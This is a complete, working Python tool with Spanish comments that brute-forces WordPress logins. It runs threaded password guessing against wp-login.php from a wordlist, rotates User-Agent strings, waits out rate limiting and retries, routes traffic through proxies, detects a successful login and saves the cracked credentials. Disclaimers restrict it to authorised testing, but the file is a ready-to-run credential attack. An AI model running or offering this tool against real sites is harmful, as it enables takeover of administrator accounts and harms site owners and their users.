#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
WordPress Login Bruteforcer - Versión mejorada para pruebas autorizadas.
Uso exclusivo en entornos propios o con permiso explícito.

USO:
  python bruteForce.py <URL_wp-login.php> [opciones]

EJEMPLOS:
  # Uso básico (usuario admin, wordlist por defecto cain.txt)
  python bruteForce.py http://ejemplo.com/wp-login.php

  # Especificando usuario y wordlist
  python bruteForce.py http://ejemplo.com/wp-login.php -u admin -w rockyou.txt

  # Con 10 hilos, retardo de 1 segundo y guardando resultado
  python bruteForce.py http://ejemplo.com/wp-login.php -t 10 -d 1.0 -o resultado.txt

  # Usando proxy y modo verbose
  python bruteForce.py http://ejemplo.com/wp-login.php --proxy http://127.0.0.1:8080 -v

  # Sin colores (útil si redirige a fichero)
  python bruteForce.py http://ejemplo.com/wp-login.php --no-color

ARGUMENTOS:
  url                URL completa de wp-login.php (obligatorio)
  -u, --user         Nombre de usuario a atacar (default: admin)
  -w, --wordlist     Ruta al diccionario de contraseñas (default: cain.txt)
  -t, --threads      Número de hilos simultáneos (default: 5)
  -d, --delay        Retardo entre intentos en segundos (default: 0.5)
  -o, --output       Fichero donde guardar credenciales encontradas
  --proxy            Proxy HTTP (ej: http://127.0.0.1:8080)
  --no-color         Desactivar colores en la salida
  -v, --verbose      Mostrar mensajes de depuración

CARACTERÍSTICAS:
  - Barra de progreso integrada (sin dependencias externas)
  - Detección de rate-limiting (HTTP 429) con espera automática
  - Detección de éxito por redirección (302 → wp-admin)
  - Reintentos automáticos con backoff exponencial
  - Manejo limpio de Ctrl+C (SIGINT)
  - Salida con colores ANSI

AVISO LEGAL:
  Esta herramienta es solo para fines educativos y pruebas en entornos
  propios o con autorización explícita. El uso no autorizado contra
  sistemas ajenos es ilegal y está penado por la ley.
"""

from io import BytesIO
from lxml import etree
from queue import Queue, Empty
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

import argparse
import logging
import os
import random
import requests
import signal
import sys
import threading
import time

# ─── Colores ANSI ───────────────────────────────────────────────────────────
class Color:
    RESET  = '\033[0m'
    RED    = '\033[91m'
    GREEN  = '\033[92m'
    YELLOW = '\033[93m'
    CYAN   = '\033[96m'
    BOLD   = '\033[1m'
    DIM    = '\033[2m'

    @staticmethod
    def disable():
        """Desactiva colores (para terminales sin soporte o redireccion a fichero)."""
        for attr in ('RESET', 'RED', 'GREEN', 'YELLOW', 'CYAN', 'BOLD', 'DIM'):
            setattr(Color, attr, '')

# Desactivar colores si no es una terminal interactiva
if not sys.stdout.isatty():
    Color.disable()

# ─── Logging ─────────────────────────────────────────────────────────────────
class ColorFormatter(logging.Formatter):
    """Formatter que añade colores según el nivel de log."""
    LEVEL_COLORS = {
        logging.DEBUG:    Color.DIM,
        logging.INFO:     Color.CYAN,
        logging.WARNING:  Color.YELLOW,
        logging.ERROR:    Color.RED,
        logging.CRITICAL: Color.RED + Color.BOLD,
    }

    def format(self, record):
        color = self.LEVEL_COLORS.get(record.levelno, Color.RESET)
        record.msg = f"{color}{record.msg}{Color.RESET}"
        return super().format(record)

logger = logging.getLogger('bruteforce')
logger.setLevel(logging.INFO)

_handler = logging.StreamHandler(sys.stdout)
_handler.setFormatter(ColorFormatter('[%(levelname).1s] %(message)s'))
logger.addHandler(_handler)

# ─── Configuración ───────────────────────────────────────────────────────────
SUCCESS_INDICATOR = 'Welcome to WordPress!'
TIMEOUT = 10
MAX_RETRIES = 3
BACKOFF_FACTOR = 1

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; rv:78.0) Gecko/20100101 Firefox/78.0',
]


# ─── Funciones auxiliares ────────────────────────────────────────────────────

def get_words(wordlist_path: str) -> Queue:
    """Lee el archivo de contraseñas y devuelve una Queue con cada línea."""
    try:
        with open(wordlist_path, 'r', encoding='latin-1') as f:
            raw_words = f.read()
    except FileNotFoundError:
        logger.critical("El archivo '%s' no existe.", wordlist_path)
        sys.exit(1)
    except Exception as e:
        logger.critical("Error leyendo el wordlist: %s", e)
        sys.exit(1)

    words = Queue()
    for word in raw_words.splitlines():
        stripped = word.strip()
        if stripped:
            words.put(stripped)
    return words


def get_params(content: bytes) -> dict:
    """Extrae todos los campos input del formulario de login."""
    params = {}
    try:
        parser = etree.HTMLParser()
        tree = etree.parse(BytesIO(content), parser=parser)
        for elem in tree.findall('//input'):
            name = elem.get('name')
            if name:
                params[name] = elem.get('value', '')
    except Exception as e:
        logger.error("Error parseando el formulario: %s", e)
    return params


def build_session(proxies: dict | None = None) -> requests.Session:
    """Crea una sesión HTTP con reintentos automáticos y User-Agent aleatorio."""
    session = requests.Session()
    session.headers.update({'User-Agent': random.choice(USER_AGENTS)})

    retry_strategy = Retry(
        total=MAX_RETRIES,
        backoff_factor=BACKOFF_FACTOR,
        status_forcelist=[500, 502, 503, 504],
        allowed_methods=['GET', 'POST'],
    )
    adapter = HTTPAdapter(max_retries=retry_strategy)
    session.mount('http://', adapter)
    session.mount('https://', adapter)

    if proxies:
        session.proxies.update(proxies)

    return session


# ─── Barra de progreso ───────────────────────────────────────────────────────

class ProgressTracker:
    """Contador thread-safe con barra de progreso en terminal."""

    def __init__(self, total: int):
        self.total = total
        self.current = 0
        self._lock = threading.Lock()

    def increment(self):
        with self._lock:
            self.current += 1

    def display(self, extra: str = ''):
        with self._lock:
            pct = (self.current / self.total * 100) if self.total else 0
            bar_len = 30
            filled = int(bar_len * self.current // self.total) if self.total else 0
            bar = '█' * filled + '░' * (bar_len - filled)
            line = f"\r{Color.DIM}[{bar}] {self.current}/{self.total} ({pct:5.1f}%) {extra}{Color.RESET}"
            sys.stdout.write(line)
            sys.stdout.flush()


# ─── Motor de fuerza bruta ───────────────────────────────────────────────────

class Bruter:
    def __init__(self, username: str, url: str, delay: float = 0,
                 proxies: dict | None = None, output_file: str | None = None):
        self.username = username
        self.url = url
        self.delay = delay
        self.proxies = proxies
        self.output_file = output_file
        self.stop_event = threading.Event()
        self.progress: ProgressTracker | None = None

        logger.info("Iniciando ataque contra %s", url)
        logger.info("Usuario: %s%s%s", Color.BOLD, username, Color.RESET)
        logger.info("Retardo entre intentos: %.1f s", delay)
        if proxies:
            logger.info("Usando proxies: %s", proxies)
        if output_file:
            logger.info("Resultados se guardarán en: %s", output_file)

    # ── lanzar hilos ──

    def run_bruteforce(self, passwords: Queue, num_threads: int = 5):
        """Lanza múltiples hilos para probar contraseñas."""
        self.progress = ProgressTracker(passwords.qsize())

        threads = []
        for _ in range(num_threads):
            t = threading.Thread(target=self._web_bruter, args=(passwords,))
            t.daemon = True
            t.start()
            threads.append(t)

        try:
            for t in threads:
                while t.is_alive():
                    t.join(timeout=0.5)
        except KeyboardInterrupt:
            logger.warning("\nInterrupción recibida (Ctrl+C). Deteniendo hilos…")
            self.stop_event.set()
            # Vaciar la cola para que los hilos salgan del bucle
            while not passwords.empty():
                try:
                    passwords.get_nowait()
                except Empty:
                    break
            for t in threads:
                t.join(timeout=2)

        # Salto de línea tras la barra de progreso
        sys.stdout.write('\n')

    # ── hilo worker ──

    def _web_bruter(self, passwords: Queue):
        """Hilo worker: obtiene el formulario y prueba contraseñas."""
        session = build_session(self.proxies)

        # Obtener campos ocultos del formulario
        try:
            resp0 = session.get(self.url, timeout=TIMEOUT, allow_redirects=True)
            params = get_params(resp0.content)
        except requests.exceptions.RequestException as e:
            logger.error("Error conectando al objetivo: %s", e)
            return

        params['log'] = self.username

        while not passwords.empty() and not self.stop_event.is_set():
            if self.delay > 0:
                time.sleep(self.delay)

            try:
                passwd = passwords.get(timeout=1)
            except Empty:
                break

            self.progress.increment()
            self.progress.display(extra=f'{self.username}:{passwd}')

            params['pwd'] = passwd

            try:
                resp = session.post(
                    self.url, data=params, timeout=TIMEOUT,
                    allow_redirects=False,   # capturar redirecciones
                )

                # ── Detectar rate-limiting ──
                if resp.status_code == 429:
                    retry_after = int(resp.headers.get('Retry-After', 30))
                    logger.warning(
                        "Rate-limit detectado (429). Esperando %d s…", retry_after
                    )
                    time.sleep(retry_after)
                    passwords.put(passwd)  # reinsertar para reintentar
                    continue

                # ── Detectar éxito ──
                success = False
                location = resp.headers.get('Location', '')

                # Método 1: redirección 302 hacia wp-admin (NO wp-login.php)
                if resp.status_code in (301, 302, 303, 307, 308):
                    if 'wp-admin' in location and 'wp-login.php' not in location:
                        success = True

                # Método 2: seguir la redirección y comprobar contenido
                if not success and resp.is_redirect and location:
                    try:
                        follow = session.get(location, timeout=TIMEOUT)
                        content = follow.content.decode('utf-8', errors='ignore')
                        # Éxito solo si aparece el indicador Y NO hay errores de login
                        login_errors = ['login_error', 'loginfail', 'wp-login.php', 'ERROR']
                        if SUCCESS_INDICATOR in content and not any(err in content for err in login_errors):
                            success = True
                    except requests.exceptions.RequestException:
                        pass

                if success:
                    self._on_success(passwd)
                    # Vaciar la cola
                    while not passwords.empty():
                        try:
                            passwords.get_nowait()
                        except Empty:
                            break
                    break

            except requests.exceptions.RequestException as e:
                logger.error("Error en petición con '%s': %s", passwd, e)
            except Exception as e:
                logger.error("Error inesperado: %s", e)

    # ── éxito ──

    def _on_success(self, passwd: str):
        """Se ejecuta al encontrar credenciales válidas."""
        self.stop_event.set()

        # Limpiar la línea de progreso
        sys.stdout.write('\r' + ' ' * 80 + '\r')
        sys.stdout.flush()

        msg = (
            f"\n{'=' * 50}\n"
            f"{Color.GREEN}{Color.BOLD}[+] ¡ÉXITO! Credenciales encontradas:{Color.RESET}\n"
            f"    Usuario:    {Color.BOLD}{self.username}{Color.RESET}\n"
            f"    Contraseña: {Color.BOLD}{passwd}{Color.RESET}\n"
            f"{'=' * 50}\n"
        )
        print(msg)

        if self.output_file:
            try:
                with open(self.output_file, 'a', encoding='utf-8') as f:
                    f.write(f"{self.username}:{passwd}\n")
                logger.info("Credenciales guardadas en '%s'", self.output_file)
            except IOError as e:
                logger.error("No se pudo escribir en '%s': %s", self.output_file, e)

    @property
    def found(self) -> bool:
        return self.stop_event.is_set()


# ─── CLI ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description='WordPress Login Bruteforcer (solo uso autorizado)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            'Ejemplos:\n'
            '  %(prog)s http://ejemplo.com/wp-login.php\n'
            '  %(prog)s http://ejemplo.com/wp-login.php -u admin -w rockyou.txt -t 10\n'
            '  %(prog)s http://ejemplo.com/wp-login.php -o resultados.txt --no-color'
        ),
    )
    parser.add_argument('url',
        help='URL completa de wp-login.php')
    parser.add_argument('-u', '--user', default='admin',
        help='Nombre de usuario (default: admin)')
    parser.add_argument('-w', '--wordlist', default='cain.txt',
        help='Ruta al diccionario (default: cain.txt)')
    parser.add_argument('-t', '--threads', type=int, default=5,
        help='Número de hilos (default: 5)')
    parser.add_argument('-d', '--delay', type=float, default=0.5,
        help='Retardo entre intentos en segundos (default: 0.5)')
    parser.add_argument('-o', '--output',
        help='Fichero donde guardar credenciales encontradas')
    parser.add_argument('--proxy',
        help='Proxy HTTP (ej: http://127.0.0.1:8080)')
    parser.add_argument('--no-color', action='store_true',
        help='Desactivar colores en la salida')
    parser.add_argument('-v', '--verbose', action='store_true',
        help='Mostrar mensajes de depuración')
    args = parser.parse_args()

    # Configuración de colores y logging
    if args.no_color:
        Color.disable()
    if args.verbose:
        logger.setLevel(logging.DEBUG)

    print(f"\n{Color.BOLD}  ╔══════════════════════════════════════════════╗")
    print(f"  ║   WordPress Login Bruteforcer v2.0           ║")
    print(f"  ║   Solo para uso educativo / autorizado       ║")
    print(f"  ╚══════════════════════════════════════════════╝{Color.RESET}\n")

    # Cargar lista de contraseñas
    passwords = get_words(args.wordlist)
    total = passwords.qsize()
    logger.info("Cargadas %d contraseñas desde '%s'", total, args.wordlist)

    if total == 0:
        logger.critical("El wordlist está vacío. Nada que probar.")
        sys.exit(1)

    # Configurar proxy
    proxies = None
    if args.proxy:
        proxies = {'http': args.proxy, 'https': args.proxy}

    # Iniciar fuerza bruta
    bruter = Bruter(
        args.user, args.url,
        delay=args.delay,
        proxies=proxies,
        output_file=args.output,
    )
    bruter.run_bruteforce(passwords, num_threads=args.threads)

    if not bruter.found:
        logger.warning(
            "No se encontró la contraseña. Prueba con otro diccionario o usuario."
        )


if __name__ == '__main__':
    main()